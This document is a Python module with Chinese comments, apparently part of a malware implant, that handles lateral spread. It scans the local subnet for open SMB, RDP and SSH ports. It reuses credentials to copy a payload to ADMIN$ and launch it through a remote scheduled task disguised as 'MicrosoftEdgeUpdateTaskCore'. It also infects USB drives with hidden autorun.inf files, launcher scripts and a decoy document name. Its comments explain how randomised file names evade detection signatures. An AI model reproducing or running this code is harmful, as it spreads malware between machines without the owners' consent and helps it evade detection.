# -*- coding: utf-8 -*-
"""植入体横向传播（LAN 扫描 / SMB / USB；自 ops.py 拆出，1.0.7）。"""
import os
import shutil
import socket
import sys
import threading
import time

from .ops_common import _IS_WIN, _run, _self_paths
from .ops_win import _run_name


def lan_scan(cidr=None, timeout=0.6, max_hosts=254):
    """扫描本机所在 /24 网段的存活主机（ICMP 不可靠时用 TCP 探测）。

    返回 [{"ip":..., "ports":[...]}]。只做探测，不做任何利用。
    """
    ip = _primary_ip()
    if cidr:
        prefix = cidr
    else:
        prefix = ip.rsplit(".", 1)[0]
    base = prefix + "."

    probes = [445, 139, 135, 3389, 22, 80, 443, 8080]
    alive = []
    lock = threading.Lock()

    def check(n):
        host = base + str(n)
        if host == ip:
            return
        open_ports = []
        for port in probes:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(timeout)
            try:
                if s.connect_ex((host, port)) == 0:
                    open_ports.append(port)
            except Exception:
                pass
            finally:
                s.close()
        if open_ports:
            with lock:
                alive.append({"ip": host, "ports": open_ports})

    threads = []
    for n in range(1, min(max_hosts, 255)):
        t = threading.Thread(target=check, args=(n,), daemon=True)
        t.start()
        threads.append(t)
        if len(threads) >= 64:
            for x in threads:
                x.join(timeout=3)
            threads = []
    for x in threads:
        x.join(timeout=3)
    alive.sort(key=lambda x: tuple(int(p) for p in x["ip"].split(".")))
    return {"local_ip": ip, "segment": prefix + ".0/24", "hosts": alive}


def smb_lateral(host, user="", password="", payload=None, share="ADMIN$"):
    """凭据复用 + 远程计划任务。仅当已持有目标凭据时可用。

    步骤：net use 挂载 -> 复制 payload -> schtasks 远程创建 -> 触发。
    """
    if not payload:
        _, payload = _self_paths()
    steps = []
    rc, out = _run(["net", "use", r"\\%s\%s" % (host, share),
                    "/user:%s" % user, password])
    steps.append(("net use", rc, out.strip()[:200]))
    if rc != 0:
        return {"ok": False, "steps": steps}

    remote_dir = r"\\%s\%s" % (host, share)
    # 远程投放文件名同样不能用固定名（固定名 = 固定特征），
    # 且必须保留真实扩展名，计划任务虽然用 python 显式拉起（不受
    # ShellExecute 扩展名语义影响），但 .pyz 摆在共享目录里一眼可疑。
    target = os.path.join(remote_dir, _run_name() + ".pyz")
    try:
        shutil.copy2(payload, target)
        steps.append(("copy", 0, target))
    except Exception as exc:
        steps.append(("copy", -1, str(exc)))
        return {"ok": False, "steps": steps}

    task = "MicrosoftEdgeUpdateTaskCore"
    py = sys.executable
    rc, out = _run(["schtasks", "/create", "/s", host, "/tn", task,
                    "/tr", '"%s" "%s"' % (py, target),
                    "/sc", "onlogon", "/f"])
    steps.append(("schtasks create", rc, out.strip()[:200]))
    rc2, out2 = _run(["schtasks", "/run", "/s", host, "/tn", task])
    steps.append(("schtasks run", rc2, out2.strip()[:200]))
    _run(["net", "use", r"\\%s\%s" % (host, share), "/delete", "/y"])

    return {"ok": rc2 == 0, "steps": steps}


def usb_spread(payload=None, poll=30):
    """监控可移动磁盘，插入后自动投放副本 + autorun.inf。

    作为后台线程运行，返回一句启动说明。
    """
    if not payload:
        _, payload = _self_paths()

    def loop():
        seen = set()
        while True:
            for root in _removable_roots():
                if root in seen:
                    continue
                seen.add(root)
                try:
                    # autorun.inf 的 open= 由 Explorer 用 ShellExecute 执行，
                    # 同样按扩展名查关联。原来固定写 .pyz，无关联。
                    # 插入 U 盘后双击盘符什么也不会发生（而且是静默的）。
                    #
                    # 现在：exe 形态直接投 exe 并在 autorun 里指向它；
                    # 非 exe 形态投 .pyz + 一个 .cmd 包装，autorun 指向 .cmd。
                    base = _run_name()
                    if payload.lower().endswith(".exe"):
                        fname = base + ".exe"
                        dst = os.path.join(root, fname)
                        shutil.copy2(payload, dst)
                    else:
                        fname = base + ".cmd"
                        pyz = os.path.join(root, base + ".pyz")
                        shutil.copy2(payload, pyz)
                        dst = os.path.join(root, fname)
                        with open(dst, "w", encoding="gbk", newline="") as fh:
                            fh.write('@echo off\r\nstart "" /min "%s" "%s"\r\n'
                                     % (sys.executable, pyz))
                    autorun = os.path.join(root, "autorun.inf")
                    with open(autorun, "w", encoding="gbk", newline="") as fh:
                        fh.write("[autorun]\r\nopen=%s\r\n" % fname
                                 + "icon=%SystemRoot%\\system32\\shell32.dll,21\r\n"
                                 + "action=打开驱动器\r\n")
                    if _IS_WIN:
                        _run(["attrib", "+h", "+s", autorun])
                    # 再放一个 lnk 伪装的副本，覆盖不开 autorun 的机器
                    shutil.copy2(payload, os.path.join(root, "文档资料.pyz"))
                except Exception:
                    pass
            time.sleep(poll)

    threading.Thread(target=loop, daemon=True).start()
    return "U 盘传播监控已启动（每 %ds 检查一次）" % poll


def _removable_roots():
    """枚举可移动盘符。Windows 用 GetDriveType，Linux 扫 /media 与 /run/media。"""
    roots = []
    if _IS_WIN:
        import ctypes
        DRIVE_REMOVABLE = 2
        bitmask = ctypes.windll.kernel32.GetLogicalDrives()
        for i in range(26):
            if bitmask & (1 << i):
                letter = chr(65 + i) + ":\\"
                if ctypes.windll.kernel32.GetDriveTypeW(letter) == DRIVE_REMOVABLE:
                    roots.append(letter)
    else:
        for base in ("/media", "/run/media", "/Volumes"):
            if not os.path.isdir(base):
                continue
            for name in os.listdir(base):
                p = os.path.join(base, name)
                if os.path.isdir(p):
                    roots.append(p)
    return roots


def _primary_ip():
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        ip = s.getsockname()[0]
        s.close()
        return ip
    except Exception:
        return "127.0.0.1"
